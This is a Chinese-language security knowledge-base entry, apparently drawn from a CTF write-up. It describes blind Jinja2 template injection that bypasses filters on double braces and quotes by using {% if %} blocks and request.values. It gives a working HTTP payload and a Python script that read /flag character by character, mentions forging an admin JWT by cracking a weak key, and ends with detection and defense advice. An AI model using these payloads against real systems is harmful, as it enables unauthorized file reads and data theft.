---
id: web-python-ssti-jinja2-if-statement-request-values-quoteless-blind-read
title: Jinja2 SSTI 过滤双花括号与引号：改用 {% if %} 语句块做布尔 oracle，request.values 传类链名/文件路径/字符集，subclasses()[40]("/flag").read()[i] 逐字符比较盲注
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-if-statement-request-values-quoteless-blind-char-compare
tags:
- ssti
- jinja2
- python
- flask
- blind
- boolean-based
- quote-filter
- request-object
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:31:54+08:00'
  notes: 已对照原文与截图核对：双花括号被过滤后用 {% if %} 语句块做布尔判定、单双引号被过滤时用 request.values a-e 传类链/路径/字符集、e[18] 比较返回 good、逐字符盲注脚本均与截图一致；域名与 flag 值已匿名/打码；未实际复现
url: /docs/web/python/ssti/web-python-ssti-jinja2-if-statement-request-values-quoteless-blind-read/
draft: false
kb_aliases:
- '{% if %} 绕过双花括号过滤'
- SSTI 禁双花括号
- request.values 传引号内容
- 无引号 SSTI 盲注
- Jinja2 条件语句布尔盲注
- subclasses()[40] 读文件
---

## 一句话结论

当 Jinja2 SSTI 把 `{{ }}` 和单双引号都过滤掉时，仍可用 `{% if 条件 %}标记{% endif %}` 语句块做布尔盲注：把 `__class__`/`__base__`/`__subclasses__`、文件路径 `/flag` 和字符集分别放进查询参数 a–e，用 `request.values.a` 等取值（模板里不出现任何引号），用 `()[request.values.a][request.values.b][request.values.c]()[40](request.values.d).read()[i]` 读 `/flag` 第 i 个字节并与 `request.values.e[j]` 比较；条件为真时响应出现块内标记，脚本逐位置遍历字符集即可还原整个 flag。

## 原理

- 注入点在留言板正文（`text` 参数），内容被当成 Jinja2 模板渲染。`{{ }}` 写法被过滤（原文「过滤了 {{}} 的写法」），直接表达式回显走不通。
- **`{% %}` 语句块替代**：`{% if 表达式 %}内容1{% else %}内容2{% endif %}` 不依赖 `{{ }}`；条件为真时块内文本被渲染进响应。原文先用 `{% if False %}1{% else %}0{% endif %}` 验证语句被解析，响应 `<p>0</p>`。
- **引号绕过**：单双引号被过滤，模板里不能写字符串字面量。Flask 的 `request.values`（GET+POST 参数合并）用来携带全部字符串：
  - `a=__class__`、`b=__base__`、`c=__subclasses__`（属性名链）；
  - `d=/flag`（文件路径）；
  - `e=}-{0123456789abcdefghijklmnopqrstuvwxyz`（字符集）。
  模板中只出现 `request.values.a` 等取值表达式与下标。
- **读文件链**：`()` 是空元组实例，`()[__class__][__base__][__subclasses__]()[40]` 取对象基类子类列表的下标 40（原文环境中是一个可直接用路径构造的文件类；该索引随 Python 版本和已导入模块变化），`(...)(request.values.d).read()` 得到 `/flag` 内容，`[i]` 取第 i 个字符。
- **比较与标记**：`request.values.e[j] == ...read()[i]`。`e[18]` 是字符集里的 `f`（`}`、`-`、`{`、`0-9`、`a-z` 排序后下标 18），与 `/flag` 首字符 `f` 相等 → 响应出现 `good`（原文图 28）。盲注时块内写固定标记 `getflag`，响应含 `getflag` 即该字符正确。
- **前置**：留言板仅 admin 可用，需先拿到 admin 的 JWT——原文用普通用户 token 经 c-jwt-cracker 离线爆破出弱 HS256 密钥并伪造 admin token（见 [[web-generic-jwt-weak-hmac-key-bruteforce]]）。

## 触发条件

- Flask/Jinja2 SSTI（用户输入被拼进模板渲染），留言板等入口需 admin 权限时需先有可用 admin JWT；
- `{{ }}` 被过滤（或输出无回显），但 `{% %}` 语句块可用；单双引号被过滤；
- `request` 对象在模板上下文中（Flask 默认）；
- 响应能区分条件真/假（这里靠 `{% if %}` 块内静态标记）；
- 目标环境的 `__subclasses__()` 能找到可用路径构造的文件类。

## 利用步骤

1. 确认 SSTI 与过滤：`{{7*7}}` 被封；提交 `{% if False %}1{% else %}0{% endif %}` 响应出现 `0`，说明语句块可用。
2. 确认 `request.values` 可用：把属性名/路径放进 GET/POST 参数并在模板里引用（原文用 `a=__class__&b=__base__&c=__subclasses__&d=/flag&e=...`）。
3. 确定文件类下标：原文环境 `()[__class__][__base__][__subclasses__]()[40]` 即可用路径构造并 `.read()`。
4. 发验证 payload：
   `text={% if request.values.e[18] == ()[request.values.a][request.values.b][request.values.c]()[40](request.values.d).read()[0]%}good{%endif%}&a=__class__&b=__base__&c=__subclasses__&d=/flag&e=}-{0123456789abcdefghijklmnopqrstuvwxyz`
   响应出现 `good` 说明链成立。
5. 用脚本对 i=0..49、j 遍历字符集逐个 POST（cookie 带 admin JWT，块内标记 `getflag`），响应含 `getflag` 即 `e[j]` 等于 `/flag` 第 i 个字节，拼出 flag 直到 `}`。

## PoC

```text
POST /bbs HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: token=<admin JWT>

text={% if request.values.e[18] == ()[request.values.a][request.values.b][request.values.c]()[40](request.values.d).read()[0]%}good{%endif%}&a=__class__&b=__base__&c=__subclasses__&d=/flag&e=}-{0123456789abcdefghijklmnopqrstuvwxyz
```

```python
import requests
url = "http://target/bbs"
cookie = {"token": "<admin JWT>"}
chars = "}-{0123456789abcdefghijklmnopqrstuvwxyz"
flag = ""
for i in range(50):
    for j, ch in enumerate(chars):
        data = {
            "text": "{%% if request.values.e[%d] == ()[request.values.a][request.values.b][request.values.c]()[40](request.values.d).read()[%d]%%}getflag{%%endif%%}" % (j, i),
            "a": "__class__", "b": "__base__", "c": "__subclasses__",
            "d": "/flag", "e": chars,
        }
        r = requests.post(url, data=data, cookies=cookie)
        if "getflag" in r.text:
            flag += ch
            print(flag)
            if ch == "}":
                raise SystemExit
            break
```

## 变体与关联

- 变体：`{{ }}` 被禁时，除 `{% if %}` 外若 `{% set %}`/`{% print %}` 可用可直接输出；无引号时 `request.values` 也可换成 `request.args`、`request.form`、`request.cookies`、`request.headers` 承载字符串。
- 变体：读取目标可换任意路径；`read()[i]` 可换 `read()[i:j] == ...` 或长度比较；子类索引需按环境枚举（如 `_io.FileIO`、`file` 等）。
- 关联：[[web-python-ssti-jinja2-request-method-key-form-args-headers-slice]]（request.method 作键、切片取属性名，同为引号过滤下用 request 取值）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（request.args 拆分 + hex + attr）、[[web-python-ssti-jinja2-blind-exec-hex-route-backdoor]]（同样在 {{}} 被禁时用 {% if %} 语句块，但走 exec 十六进制注册路由）、[[web-generic-ssti-template-delimiter-equivalent-conditional-blind]]（条件语法作 oracle 的一般思路）、[[web-python-ssti-jinja2-boolean-error-blind]]（1/(条件) 状态码 oracle）。
- 边界：启用 SandboxedEnvironment、移除 request、`{% %}` 也被禁时本链失效；子类索引随环境变化需实测。

## 检测与防御

- 防御：不要把用户输入当模板渲染；必须动态渲染时用 `jinja2.sandbox.SandboxedEnvironment` 并限制 dunder 属性；留言板等管理功能做真实权限校验（不能只凭可伪造的 JWT）；黑名单 `{{`/`{%`/`request` 仅是缓解。
- 检测：参数中出现 `{% if`、`request.values`、`__class__`/`__base__`/`__subclasses__`、`read()[` 组合；同一会话大量仅 `e` 参数与下标变化的请求（逐字符盲注特征）；对 `{%`、`request.` 组合告警。
